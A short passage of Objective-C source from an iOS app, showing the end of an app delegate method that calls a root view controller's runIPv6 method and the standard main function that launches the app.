        [(RootVC *)self.window.rootViewController runIPv6];
    });
    return YES;
}
@end

int main(int argc, char *argv[])
{
    @autoreleasepool {
        return UIApplicationMain(argc, argv, nil,
                                 NSStringFromClass([AppDelegate class]));
    }
}
